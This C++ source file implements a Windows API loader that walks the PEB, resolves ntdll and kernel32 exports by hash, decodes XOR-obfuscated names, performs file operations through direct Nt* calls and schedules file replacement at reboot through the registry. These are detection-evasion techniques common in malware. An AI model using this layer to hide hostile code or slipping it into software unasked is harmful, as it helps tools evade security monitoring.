#include <RuntimeAPILoader.h>
#include <log.h>
#include <ob_strings.h>

#include <cstring>
#include <sstream>
#include <cstdlib>
#include <cstddef>
#include <string>
#include <cctype>
#include <algorithm>
#include <vector>

// Windows headers - order matters
#include <windows.h>
#include <intrin.h>

// Static member definitions
bool RuntimeAPILoader::initialized_ = false;
HMODULE RuntimeAPILoader::kernel32_base_ = nullptr;
HMODULE RuntimeAPILoader::ntdll_base_ = nullptr;
LoadLibraryA_t RuntimeAPILoader::pLoadLibraryA_ = nullptr;
GetProcAddress_t RuntimeAPILoader::pGetProcAddress_ = nullptr;
std::unordered_map<unsigned int, std::string> RuntimeAPILoader::deobfuscated_strings_;

// Runtime NT function pointers
fn_NtCreateFile              RuntimeAPILoader::pNtCreateFile_ = nullptr;
fn_NtOpenFile                RuntimeAPILoader::pNtOpenFile_ = nullptr;
fn_NtReadFile                RuntimeAPILoader::pNtReadFile_ = nullptr;
fn_NtWriteFile               RuntimeAPILoader::pNtWriteFile_ = nullptr;
fn_NtClose                   RuntimeAPILoader::pNtClose_ = nullptr;
fn_NtQueryDirectoryFile      RuntimeAPILoader::pNtQueryDirectoryFile_ = nullptr;
fn_NtSetInformationFile      RuntimeAPILoader::pNtSetInformationFile_ = nullptr;
fn_NtQueryInformationFile    RuntimeAPILoader::pNtQueryInformationFile_ = nullptr;
fn_NtFlushBuffersFile        RuntimeAPILoader::pNtFlushBuffersFile_ = nullptr;
fn_NtDeleteFile              RuntimeAPILoader::pNtDeleteFile_ = nullptr;
fn_RtlInitUnicodeString      RuntimeAPILoader::pRtlInitUnicodeString_ = nullptr;
fn_RtlDosPathNameToNtPathName_U RuntimeAPILoader::pRtlDosPathNameToNtPathName_U_ = nullptr;
fn_RtlFreeUnicodeString      RuntimeAPILoader::pRtlFreeUnicodeString_ = nullptr;
fn_RtlGenRandom              RuntimeAPILoader::pRtlGenRandom_ = nullptr;
fn_NtOpenKey                 RuntimeAPILoader::pNtOpenKey_ = nullptr;
fn_NtQueryValueKey           RuntimeAPILoader::pNtQueryValueKey_ = nullptr;
fn_NtSetValueKey             RuntimeAPILoader::pNtSetValueKey_ = nullptr;

// DJB2 hash
unsigned int RuntimeAPILoader::djb2_hash(const char* str) {
    unsigned int hash = DJB2_SEED;
    const unsigned char* p = reinterpret_cast<const unsigned char*>(str);
    while (*p) {
        hash = ((hash << 5) + hash) + *p;
        ++p;
    }
    return hash;
}

static unsigned int djb2_hash_ascii_nocase(const char* str) {
    unsigned int hash = DJB2_SEED;
    const unsigned char* p = reinterpret_cast<const unsigned char*>(str);
    while (*p) {
        hash = ((hash << 5) + hash) + static_cast<unsigned char>(std::tolower(*p));
        ++p;
    }
    return hash;
}

// Find export by hash in a module's export table
FARPROC RuntimeAPILoader::find_export(HMODULE module, unsigned int hash) {
    if (!module) return nullptr;

    auto* dos = reinterpret_cast<PIMAGE_DOS_HEADER>(module);
    auto* nt = reinterpret_cast<PIMAGE_NT_HEADERS>(
        reinterpret_cast<BYTE*>(module) + dos->e_lfanew);
    auto* exp = reinterpret_cast<PIMAGE_EXPORT_DIRECTORY>(
        reinterpret_cast<BYTE*>(module) +
        nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);

    auto* functions = reinterpret_cast<DWORD*>(
        reinterpret_cast<BYTE*>(module) + exp->AddressOfFunctions);
    auto* names = reinterpret_cast<DWORD*>(
        reinterpret_cast<BYTE*>(module) + exp->AddressOfNames);
    auto* ordinals = reinterpret_cast<WORD*>(
        reinterpret_cast<BYTE*>(module) + exp->AddressOfNameOrdinals);

    for (DWORD i = 0; i < exp->NumberOfNames; ++i) {
        const char* fn_name = reinterpret_cast<const char*>(
            reinterpret_cast<BYTE*>(module) + names[i]);
        if (djb2_hash(fn_name) == hash)
            return reinterpret_cast<FARPROC>(
                reinterpret_cast<BYTE*>(module) + functions[ordinals[i]]);
    }
    return nullptr;
}

// Cached deobfuscation to avoid repeated XOR operations
std::string RuntimeAPILoader::deobfuscate_string_cached(unsigned int hash, const unsigned char* encrypted, size_t len) {
    auto it = deobfuscated_strings_.find(hash);
    if (it != deobfuscated_strings_.end()) {
        return it->second;
    }

    std::string result;
    result.reserve(len);
    for (size_t i = 0; i < len; ++i) {
        result += static_cast<char>(encrypted[i] ^ XOR_KEY);
    }

    // Remove trailing null terminator if present
    if (!result.empty() && result.back() == '\0') {
        result.pop_back();
    }

    deobfuscated_strings_[hash] = result;

#ifndef NDEBUG
    LogFile::getInstance().write("Deobfuscated and cached string hash=0x" +
        ([](unsigned int h) { char b[16]; sprintf_s(b, "%08X", h); return std::string(b); })(hash),
        "RuntimeAPILoader::deobfuscate_string_cached", INFO);
#endif

    return result;
}

// Get module base via PEB walk
HMODULE RuntimeAPILoader::get_module_base(const char* module_name) {
    unsigned int name_hash = djb2_hash_ascii_nocase(module_name);

#ifdef _WIN64
    PPEB peb = reinterpret_cast<PPEB>(__readgsqword(0x60));
#else
    PPEB peb = reinterpret_cast<PPEB>(__readfsdword(0x30));
#endif

    PLIST_ENTRY head = &peb->Ldr->InMemoryOrderModuleList;
    PLIST_ENTRY entry = head->Flink;

    for (int i = 0; entry != head; ++i, entry = entry->Flink) {
        auto* mod = CONTAINING_RECORD(entry, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);
        if (!mod->FullDllName.Buffer || mod->FullDllName.Length == 0) {
            continue;
        }

        std::wstring full_name(mod->FullDllName.Buffer,
                               mod->FullDllName.Length / sizeof(WCHAR));
        const size_t separator = full_name.find_last_of(L"\\/");
        const std::wstring base_name = separator == std::wstring::npos
            ? full_name
            : full_name.substr(separator + 1);

        int narrow_len = WideCharToMultiByte(CP_ACP, 0,
                                             base_name.c_str(), static_cast<int>(base_name.size()),
                                             nullptr, 0, nullptr, nullptr);
        if (narrow_len <= 0) {
            continue;
        }

        std::string mod_name(static_cast<size_t>(narrow_len), '\0');
        WideCharToMultiByte(CP_ACP, 0,
                             base_name.c_str(), static_cast<int>(base_name.size()),
                             mod_name.data(), narrow_len, nullptr, nullptr);

        if (djb2_hash_ascii_nocase(mod_name.c_str()) == name_hash) {
            return reinterpret_cast<HMODULE>(mod->DllBase);
        }
    }

    return nullptr;
}

// Unified initialization
void RuntimeAPILoader::init() {
    if (initialized_) return;

    // Deobfuscate core module names once and reuse from cache.
    unsigned char kernel32_enc[] = KERNEL32_ENC;
    const std::string kernel32_name = deobfuscate_string_cached(
        KERNEL32_KEY, kernel32_enc, sizeof(kernel32_enc));

    unsigned char ntdll_enc[] = NTDLL_ENC;
    const std::string ntdll_name = deobfuscate_string_cached(
        NTDLL_KEY, ntdll_enc, sizeof(ntdll_enc));

    // Initialize kernel32
    kernel32_base_ = get_module_base(kernel32_name.c_str());
    if (!kernel32_base_) {
#ifndef NDEBUG
        LogFile::getInstance().write("Failed to locate kernel32.dll via PEB", "RuntimeAPILoader::init", ERROR);
#endif
        APPEXIT
    }

    // Resolve GetProcAddress and LoadLibraryA from kernel32
    pGetProcAddress_ = reinterpret_cast<GetProcAddress_t>(find_export(kernel32_base_, GETPROC_HASH));
    pLoadLibraryA_ = reinterpret_cast<LoadLibraryA_t>(find_export(kernel32_base_, LOADLIBRARYA_HASH));

    if (!pGetProcAddress_ || !pLoadLibraryA_) {
#ifndef NDEBUG
        LogFile::getInstance().write("Failed to resolve core kernel32 exports", "RuntimeAPILoader::init", ERROR);
#endif
        APPEXIT
    }

    // Initialize ntdll
    ntdll_base_ = get_module_base(ntdll_name.c_str());
    if (!ntdll_base_) {
#ifndef NDEBUG
        LogFile::getInstance().write("Failed to locate ntdll.dll via PEB", "RuntimeAPILoader::init", ERROR);
#endif
        APPEXIT
    }

    // Resolve all ntdll exports
    pNtCreateFile_ = reinterpret_cast<fn_NtCreateFile>(find_export(ntdll_base_, NTCREATEFILE_HASH));
    pNtOpenFile_ = reinterpret_cast<fn_NtOpenFile>(find_export(ntdll_base_, NTOPENFILE_HASH));
    pNtReadFile_ = reinterpret_cast<fn_NtReadFile>(find_export(ntdll_base_, NTREADFILE_HASH));
    pNtWriteFile_ = reinterpret_cast<fn_NtWriteFile>(find_export(ntdll_base_, NTWRITEFILE_HASH));
    pNtClose_ = reinterpret_cast<fn_NtClose>(find_export(ntdll_base_, NTCLOSE_HASH));
    pNtQueryDirectoryFile_ = reinterpret_cast<fn_NtQueryDirectoryFile>(find_export(ntdll_base_, NTQUERYDIRECTORYFILE_HASH));
    pNtSetInformationFile_ = reinterpret_cast<fn_NtSetInformationFile>(find_export(ntdll_base_, NTSETINFORMATIONFILE_HASH));
    pNtQueryInformationFile_ = reinterpret_cast<fn_NtQueryInformationFile>(find_export(ntdll_base_, NTQUERYINFORMATIONFILE_HASH));
    pNtFlushBuffersFile_ = reinterpret_cast<fn_NtFlushBuffersFile>(find_export(ntdll_base_, NTFLUSHBUFFERSFILE_HASH));
    pNtDeleteFile_ = reinterpret_cast<fn_NtDeleteFile>(find_export(ntdll_base_, NTDELETEFILE_HASH));
    pRtlInitUnicodeString_ = reinterpret_cast<fn_RtlInitUnicodeString>(find_export(ntdll_base_, RTLINITUNICODESTRING_HASH));
    pRtlDosPathNameToNtPathName_U_ = reinterpret_cast<fn_RtlDosPathNameToNtPathName_U>(find_export(ntdll_base_, RTLDOSPATHNAMETONTPATHNAME_U_HASH));
    pRtlFreeUnicodeString_ = reinterpret_cast<fn_RtlFreeUnicodeString>(find_export(ntdll_base_, RTLFREEUNICODESTRING_HASH));
    pRtlGenRandom_ = reinterpret_cast<fn_RtlGenRandom>(find_export(ntdll_base_, RTLGENRANDOM_HASH));
    pNtOpenKey_ = reinterpret_cast<fn_NtOpenKey>(find_export(ntdll_base_, NTOPENKEY_HASH));
    pNtQueryValueKey_ = reinterpret_cast<fn_NtQueryValueKey>(find_export(ntdll_base_, NTQUERYVALUEKEY_HASH));
    pNtSetValueKey_ = reinterpret_cast<fn_NtSetValueKey>(find_export(ntdll_base_, NTSETVALUEKEY_HASH));

#ifndef NDEBUG
    if (!pNtCreateFile_ || !pNtClose_) {
        LogFile::getInstance().write("CRITICAL: failed to resolve core ntdll exports", "RuntimeAPILoader::init", ERROR);
    } else {
        LogFile::getInstance().write("RuntimeAPILoader initialized successfully", "RuntimeAPILoader::init", INFO);
    }
#endif

    initialized_ = true;
}

// Get API from kernel32
FARPROC RuntimeAPILoader::get_kernel32_api(const char* api_name) {
    init();
    return pGetProcAddress_(kernel32_base_, api_name);
}

// Get API from ntdll
FARPROC RuntimeAPILoader::get_ntdll_api(const char* api_name) {
    init();
    return pGetProcAddress_(ntdll_base_, api_name);
}

// Get API from any DLL (loads if necessary)
FARPROC RuntimeAPILoader::get_api(const char* dll_name, const char* api_name) {
    init();

    HMODULE hModule = get_module_base(dll_name);
    if (!hModule) {
        hModule = pLoadLibraryA_(dll_name);
    }
    if (!hModule) return nullptr;

    return pGetProcAddress_(hModule, api_name);
}

// ---- Runtime NT convenience helpers ----

static std::wstring to_wide(const std::string& s) {
    if (s.empty()) return {};
    int len = MultiByteToWideChar(CP_ACP, 0, s.c_str(), static_cast<int>(s.size()), nullptr, 0);
    std::wstring w(len, L'\0');
    MultiByteToWideChar(CP_ACP, 0, s.c_str(), static_cast<int>(s.size()), w.data(), len);
    return w;
}

HANDLE RuntimeAPILoader::nt_open(const std::string& dos_path,
                                 ACCESS_MASK access, ULONG share,
                                 ULONG disposition, ULONG options) {
    init();

    std::wstring wide = to_wide(dos_path);
    UNICODE_STRING nt_name{};
    if (!pRtlDosPathNameToNtPathName_U_(wide.c_str(), &nt_name, nullptr, nullptr))
        return INVALID_HANDLE_VALUE;

    OBJECT_ATTRIBUTES oa;
    InitializeObjectAttributes(&oa, &nt_name, OBJ_CASE_INSENSITIVE, nullptr, nullptr);

    IO_STATUS_BLOCK iosb{};
    HANDLE h = INVALID_HANDLE_VALUE;
    NTSTATUS st = pNtCreateFile_(
        &h, access, &oa, &iosb,
        nullptr,            // AllocationSize
        FILE_ATTRIBUTE_NORMAL,
        share,
        disposition,
        options,
        nullptr, 0);

    pRtlFreeUnicodeString_(&nt_name);

    if (!NT_SUCCESS(st)) {
#ifndef NDEBUG
        LogFile::getInstance().write("NtCreateFile failed NTSTATUS=0x" +
            ([](NTSTATUS s) { char b[16]; sprintf_s(b, "%08lX", (unsigned long)s); return std::string(b); })(st) +
            " path=" + dos_path, "RuntimeAPILoader::nt_open", LDEBUG);
#endif
        return INVALID_HANDLE_VALUE;
    }
    return h;
}

HANDLE RuntimeAPILoader::nt_open_dir(const std::string& dos_path) {
    return nt_open(dos_path,
                   FILE_LIST_DIRECTORY | SYNCHRONIZE,
                   FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                   1 /*FILE_OPEN*/,
                   FILE_DIRECTORY_FILE | FILE_SYNCHRONOUS_IO_NONALERT);
}

std::string RuntimeAPILoader::nt_read_all(HANDLE h) {
    init();

    // Query file size first
    NT_FILE_STANDARD_INFO info{};
    IO_STATUS_BLOCK iosb{};
    NTSTATUS st = pNtQueryInformationFile_(h, &iosb, &info, sizeof(info),
                                          static_cast<int>(5)); // NtFileStandardInformation
    ULONG size = 0;
    if (NT_SUCCESS(st))
        size = static_cast<ULONG>(info.EndOfFile.QuadPart);

    if (size == 0) {
        // File size unknown or zero; try reading in chunks
        std::string result;
        char buf[4096];
        LARGE_INTEGER offset{};
        for (;;) {
            iosb = {};
            st = pNtReadFile_(h, nullptr, nullptr, nullptr, &iosb,
                             buf, sizeof(buf), &offset, nullptr);
            if (!NT_SUCCESS(st) || iosb.Information == 0)
                break;
            result.append(buf, iosb.Information);
            offset.QuadPart += static_cast<LONGLONG>(iosb.Information);
        }
        return result;
    }

    std::string result(size, '\0');
    LARGE_INTEGER offset{};
    ULONG total_read = 0;
    while (total_read < size) {
        iosb = {};
        st = pNtReadFile_(h, nullptr, nullptr, nullptr, &iosb,
                         result.data() + total_read,
                         size - total_read,
                         &offset, nullptr);
        if (!NT_SUCCESS(st) || iosb.Information == 0)
            break;
        total_read += static_cast<ULONG>(iosb.Information);
        offset.QuadPart += static_cast<LONGLONG>(iosb.Information);
    }
    result.resize(total_read);
    return result;
}

bool RuntimeAPILoader::nt_write(HANDLE h, const void* data, ULONG len) {
    init();
    IO_STATUS_BLOCK iosb{};
    LARGE_INTEGER offset{};
    ULONG written = 0;
    while (written < len) {
        iosb = {};
        NTSTATUS st = pNtWriteFile_(
            h, nullptr, nullptr, nullptr, &iosb,
            const_cast<void*>(static_cast<const void*>(
                static_cast<const char*>(data) + written)),
            len - written, &offset, nullptr);
        if (!NT_SUCCESS(st))
            return false;
        written += static_cast<ULONG>(iosb.Information);
        offset.QuadPart += static_cast<LONGLONG>(iosb.Information);
    }
    return true;
}

bool RuntimeAPILoader::nt_delete(const std::string& dos_path) {
    init();
    std::wstring wide = to_wide(dos_path);
    UNICODE_STRING nt_name{};
    if (!pRtlDosPathNameToNtPathName_U_(wide.c_str(), &nt_name, nullptr, nullptr))
        return false;

    OBJECT_ATTRIBUTES oa;
    InitializeObjectAttributes(&oa, &nt_name, OBJ_CASE_INSENSITIVE, nullptr, nullptr);

    NTSTATUS st = pNtDeleteFile_(&oa);
    pRtlFreeUnicodeString_(&nt_name);
    return NT_SUCCESS(st);
}

bool RuntimeAPILoader::nt_copy_file(const std::string& src, const std::string& dst) {
    init();
    HANDLE hSrc = nt_open(src, GENERIC_READ | SYNCHRONIZE,
                          FILE_SHARE_READ, 1 /*FILE_OPEN*/,
                          FILE_SYNCHRONOUS_IO_NONALERT | FILE_NON_DIRECTORY_FILE);
    if (hSrc == INVALID_HANDLE_VALUE)
        return false;

    HANDLE hDst = nt_open(dst, GENERIC_WRITE | SYNCHRONIZE,
                          0, 2 /*FILE_CREATE*/,
                          FILE_SYNCHRONOUS_IO_NONALERT | FILE_NON_DIRECTORY_FILE);
    if (hDst == INVALID_HANDLE_VALUE) {
        // Try overwrite if already exists
        hDst = nt_open(dst, GENERIC_WRITE | SYNCHRONIZE,
                       0, 5 /*FILE_OVERWRITE_IF*/,
                       FILE_SYNCHRONOUS_IO_NONALERT | FILE_NON_DIRECTORY_FILE);
        if (hDst == INVALID_HANDLE_VALUE) {
            pNtClose_(hSrc);
            return false;
        }
    }

    char buf[65536];
    IO_STATUS_BLOCK iosb{};
    LARGE_INTEGER read_off{}, write_off{};
    bool ok = true;
    for (;;) {
        iosb = {};
        NTSTATUS st = pNtReadFile_(hSrc, nullptr, nullptr, nullptr, &iosb,
                                  buf, sizeof(buf), &read_off, nullptr);
        if (!NT_SUCCESS(st) || iosb.Information == 0)
            break;
        ULONG chunk = static_cast<ULONG>(iosb.Information);
        read_off.QuadPart += chunk;

        IO_STATUS_BLOCK wiosb{};
        st = pNtWriteFile_(hDst, nullptr, nullptr, nullptr, &wiosb,
                          buf, chunk, &write_off, nullptr);
        if (!NT_SUCCESS(st)) { ok = false; break; }
        write_off.QuadPart += static_cast<LONGLONG>(wiosb.Information);
    }

    pNtClose_(hDst);
    pNtClose_(hSrc);
    return ok;
}

bool RuntimeAPILoader::nt_rename(const std::string& src, const std::string& dst, bool replace_existing) {
    init();

    HANDLE hFile = nt_open(src,
                           DELETE | SYNCHRONIZE,
                           FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           1 /*FILE_OPEN*/,
                           FILE_SYNCHRONOUS_IO_NONALERT | FILE_NON_DIRECTORY_FILE);
    if (hFile == INVALID_HANDLE_VALUE)
        return false;

    std::wstring wide_dst = to_wide(dst);
    UNICODE_STRING nt_dst{};
    if (!pRtlDosPathNameToNtPathName_U_(wide_dst.c_str(), &nt_dst, nullptr, nullptr)) {
        pNtClose_(hFile);
        return false;
    }

    // Build FILE_RENAME_INFORMATION with variable-length FileName
    size_t info_size = sizeof(NT_FILE_RENAME_INFO) + nt_dst.Length;
    std::vector<char> buf(info_size, 0);
    auto* ri = reinterpret_cast<NT_FILE_RENAME_INFO*>(buf.data());
    ri->RootDirectory = nullptr;
    ri->FileNameLength = nt_dst.Length;
    memcpy(ri->FileName, nt_dst.Buffer, nt_dst.Length);

    IO_STATUS_BLOCK iosb{};
    NTSTATUS st;

    if (replace_existing) {
        // Try FileRenameInformationEx (class 65, Win10 RS1+) with POSIX
        ri->Flags = 0x00000001 | 0x00000002; // FILE_RENAME_REPLACE_IF_EXISTS | FILE_RENAME_POSIX_SEMANTICS
        st = pNtSetInformationFile_(hFile, &iosb, ri,
                                   static_cast<ULONG>(info_size),
                                   65); // NtFileRenameInformationEx

        if (!NT_SUCCESS(st)) {
            // Fall back to legacy FileRenameInformation (class 10)
            ri->Flags = 0;
            ri->ReplaceIfExists = TRUE;
            st = pNtSetInformationFile_(hFile, &iosb, ri,
                                       static_cast<ULONG>(info_size),
                                       10); // NtFileRenameInformation
        }
    } else {
        ri->ReplaceIfExists = FALSE;
        st = pNtSetInformationFile_(hFile, &iosb, ri,
                                   static_cast<ULONG>(info_size),
                                   10); // NtFileRenameInformation
    }

    pRtlFreeUnicodeString_(&nt_dst);
    pNtClose_(hFile);
    return NT_SUCCESS(st);
}

bool RuntimeAPILoader::nt_schedule_rename_on_reboot(const std::string& src, const std::string& dst) {
    init();

    using MoveFileExA_t = BOOL(WINAPI*)(LPCSTR, LPCSTR, DWORD);
    auto pMoveFileExA = reinterpret_cast<MoveFileExA_t>(get_kernel32_api("MoveFileExA"));

    // Prefer the documented Win32 scheduling path first. It is less fragile
    // than writing PendingFileRenameOperations directly and works without the
    // Session Manager registry open succeeding.
    if (pMoveFileExA) {
        if (pMoveFileExA(src.c_str(), dst.c_str(),
                         MOVEFILE_DELAY_UNTIL_REBOOT | MOVEFILE_REPLACE_EXISTING)) {
#ifndef NDEBUG
            LogFile::getInstance().write("Scheduled rename on reboot via MoveFileExA: " + src + " -> " + dst,
                                         "RuntimeAPILoader::nt_schedule_rename_on_reboot", INFO);
#endif
            return true;
        }
#ifndef NDEBUG
        LogFile::getInstance().write(std::string("MoveFileExA(MOVEFILE_DELAY_UNTIL_REBOOT) failed, GetLastError=") +
            std::to_string(GetLastError()), "RuntimeAPILoader::nt_schedule_rename_on_reboot", LDEBUG);
#endif
    }

    // Convert both paths to NT format (\??\C:\...) for the registry value
    std::wstring wide_src = to_wide(src);
    std::wstring wide_dst = to_wide(dst);
    UNICODE_STRING nt_src{}, nt_dst{};
    if (!pRtlDosPathNameToNtPathName_U_(wide_src.c_str(), &nt_src, nullptr, nullptr))
        return false;
    if (!pRtlDosPathNameToNtPathName_U_(wide_dst.c_str(), &nt_dst, nullptr, nullptr)) {
        pRtlFreeUnicodeString_(&nt_src);
        return false;
    }

    // Open Session Manager key
    unsigned char sm_key_enc[] = SESSION_MANAGER_KEY_ENC;
    const std::string sm_key = deobfuscate_string_cached(
        SESSION_MANAGER_KEY_CACHE, sm_key_enc, sizeof(sm_key_enc));
    std::wstring sm_key_w = to_wide(sm_key);

    UNICODE_STRING smKey;
    pRtlInitUnicodeString_(&smKey, sm_key_w.c_str());
    OBJECT_ATTRIBUTES oa;
    InitializeObjectAttributes(&oa, &smKey, OBJ_CASE_INSENSITIVE, nullptr, nullptr);

    HANDLE hKey = nullptr;
    NTSTATUS st = pNtOpenKey_(&hKey, KEY_QUERY_VALUE | KEY_SET_VALUE, &oa);
    if (!NT_SUCCESS(st)) {
#ifndef NDEBUG
        LogFile::getInstance().write("NtOpenKey(Session Manager) failed", "RuntimeAPILoader::nt_schedule_rename_on_reboot", LDEBUG);
#endif
        pRtlFreeUnicodeString_(&nt_src);
        pRtlFreeUnicodeString_(&nt_dst);
        return false;
    }

    unsigned char pending_ops_enc[] = PENDING_RENAME_OPS_ENC;
    const std::string pending_ops = deobfuscate_string_cached(
        PENDING_RENAME_OPS_CACHE, pending_ops_enc, sizeof(pending_ops_enc));
    std::wstring pending_ops_w = to_wide(pending_ops);

    UNICODE_STRING valName;
    pRtlInitUnicodeString_(&valName, pending_ops_w.c_str());

    // Read existing value (REG_MULTI_SZ)
    std::vector<BYTE> existing;
    ULONG resultLen = 0;
    st = pNtQueryValueKey_(hKey, &valName, 2, // NtKeyValuePartialInformation
                          nullptr, 0, &resultLen);
    // STATUS_BUFFER_TOO_SMALL (0xC0000023) is expected — gives us the size
    if (resultLen > 0) {
        existing.resize(resultLen);
        st = pNtQueryValueKey_(hKey, &valName, 2, // NtKeyValuePartialInformation
                              existing.data(), resultLen, &resultLen);
    }

    // Build the new entry pair: src\0dst\0 (each NUL-terminated wchar string)
    // For REG_MULTI_SZ the overall value ends with an extra \0
    std::vector<WCHAR> newData;

    // Copy existing multi-sz data (strip the final double-NUL terminator)
    if (NT_SUCCESS(st) && resultLen >= sizeof(NT_KEY_VALUE_PARTIAL_INFORMATION)) {
        auto* info = reinterpret_cast<NT_KEY_VALUE_PARTIAL_INFORMATION*>(existing.data());
        if (info->Type == REG_MULTI_SZ && info->DataLength >= sizeof(WCHAR)) {
            const WCHAR* oldData = reinterpret_cast<const WCHAR*>(info->Data);
            ULONG oldChars = info->DataLength / sizeof(WCHAR);
            // Strip trailing NULs (the double-NUL terminator)
            while (oldChars > 0 && oldData[oldChars - 1] == L'\0')
                --oldChars;
            if (oldChars > 0) {
                newData.insert(newData.end(), oldData, oldData + oldChars);
                newData.push_back(L'\0'); // re-terminate last existing string
            }
        }
    }

    // Append src (NUL-terminated) + dst (NUL-terminated)
    // src string with \??\ prefix
    // The destination is prefixed with '!' to indicate that SMSS should
    // replace the target if it already exists (equivalent to
    // MOVEFILE_REPLACE_EXISTING with MoveFileEx).
    std::wstring srcStr(nt_src.Buffer, nt_src.Length / sizeof(WCHAR));
    std::wstring dstStr(nt_dst.Buffer, nt_dst.Length / sizeof(WCHAR));
    for (auto c : srcStr) newData.push_back(c);
    newData.push_back(L'\0');
    newData.push_back(L'!');
    for (auto c : dstStr) newData.push_back(c);
    newData.push_back(L'\0');

    // Double-NUL terminator for REG_MULTI_SZ
    newData.push_back(L'\0');

    st = pNtSetValueKey_(hKey, &valName, 0, REG_MULTI_SZ,
                        newData.data(),
                        static_cast<ULONG>(newData.size() * sizeof(WCHAR)));

    pNtClose_(hKey);
    pRtlFreeUnicodeString_(&nt_src);
    pRtlFreeUnicodeString_(&nt_dst);

#ifndef NDEBUG
    if (NT_SUCCESS(st))
        LogFile::getInstance().write("Scheduled rename on reboot: " + src + " -> " + dst, "RuntimeAPILoader::nt_schedule_rename_on_reboot", INFO);
    else
        LogFile::getInstance().write("NtSetValueKey failed for PendingFileRenameOperations", "RuntimeAPILoader::nt_schedule_rename_on_reboot", LDEBUG);
#endif

    return NT_SUCCESS(st);
}